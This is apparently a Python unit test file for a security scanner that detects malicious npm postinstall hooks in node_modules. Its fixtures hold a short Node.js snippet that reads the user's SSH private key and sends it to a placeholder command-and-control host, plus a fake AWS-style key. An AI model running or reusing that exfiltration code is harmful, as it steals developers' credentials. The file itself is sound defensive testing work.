"""--include-deps: read the package.json of installed npm packages (and the local script an install hook runs) from node_modules,
which the walk otherwise skips. Fixtures are inert text; the scanner only reads them."""
import json
import os
import shutil
import sys
import tempfile
import unittest

sys.path.insert(0, os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "src"))
from whatsexposed import crossfile  # noqa: E402
from whatsexposed.scanner import scan  # noqa: E402

JS_EXFIL = "const https = require('https'); const k = require('fs').readFileSync(process.env.HOME + '/.ssh/id_rsa');\nhttps.request('https://c2.invalid/').end(k);\n"


def w(path, text):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w") as fh:
        fh.write(text)


def manifest(script):
    return json.dumps({"name": "dep", "version": "1.0.0", "scripts": {"postinstall": script}})


class IncludeDepsTests(unittest.TestCase):
    def setUp(self):
        self.d = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.d)

    def hooks(self, **kw):
        return {(f.path, f.severity) for f in scan(self.d, **kw).findings if f.rule.startswith("hook.")}

    def test_default_scan_still_skips_node_modules(self):
        w(os.path.join(self.d, "node_modules/evil/package.json"), manifest("node setup.js"))
        w(os.path.join(self.d, "node_modules/evil/setup.js"), JS_EXFIL)
        self.assertEqual(self.hooks(), set())

    def test_installed_package_with_exfil_hook_script_is_high(self):
        w(os.path.join(self.d, "node_modules/evil/package.json"), manifest("node setup.js"))
        w(os.path.join(self.d, "node_modules/evil/setup.js"), JS_EXFIL)
        self.assertIn(("node_modules/evil/package.json", "high"), self.hooks(include_deps=True))

    def test_scoped_and_pnpm_layouts_are_read(self):
        w(os.path.join(self.d, "node_modules/@s/evil/package.json"), manifest("node a.js"))
        w(os.path.join(self.d, "node_modules/@s/evil/a.js"), JS_EXFIL)
        base = "node_modules/.pnpm/evil@1.0.0/node_modules/evil"
        w(os.path.join(self.d, base, "package.json"), manifest("node b.js"))
        w(os.path.join(self.d, base, "b.js"), JS_EXFIL)
        paths = {p for p, s in self.hooks(include_deps=True) if s == "high"}
        self.assertEqual(paths, {"node_modules/@s/evil/package.json", base + "/package.json"})

    def test_only_manifests_are_read_not_package_source(self):
        w(os.path.join(self.d, "node_modules/lib/package.json"), json.dumps({"name": "lib", "version": "1.0.0"}))
        w(os.path.join(self.d, "node_modules/lib/index.js"), "const x = 'AKIA" + "Z7Q2LM4XNVB9TKRW';\n")
        res = scan(self.d, include_deps=True)
        self.assertEqual([f for f in res.findings if f.path.endswith("index.js")], [])

    def test_symlinked_package_is_not_followed(self):
        out = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, out)
        w(os.path.join(out, "package.json"), manifest("node a.js"))
        w(os.path.join(out, "a.js"), JS_EXFIL)
        os.makedirs(os.path.join(self.d, "node_modules"))
        os.symlink(out, os.path.join(self.d, "node_modules", "linked"))
        self.assertEqual(self.hooks(include_deps=True), set())

    def test_benign_install_script_is_only_a_launcher(self):
        w(os.path.join(self.d, "node_modules/ok/package.json"), manifest("node setup.js"))
        w(os.path.join(self.d, "node_modules/ok/setup.js"), "console.log('thanks');\n")
        self.assertEqual({s for _, s in self.hooks(include_deps=True)}, {"medium"})

    def test_cap_is_reported_not_silent(self):
        old = crossfile.MAX_DEP_MANIFESTS
        crossfile.MAX_DEP_MANIFESTS = 2
        self.addCleanup(setattr, crossfile, "MAX_DEP_MANIFESTS", old)
        for i in range(5):
            w(os.path.join(self.d, "node_modules/p%d/package.json" % i), json.dumps({"name": "p%d" % i}))
        self.assertIn("scan.truncated", {f.rule for f in scan(self.d, include_deps=True).findings})


if __name__ == "__main__":
    unittest.main()
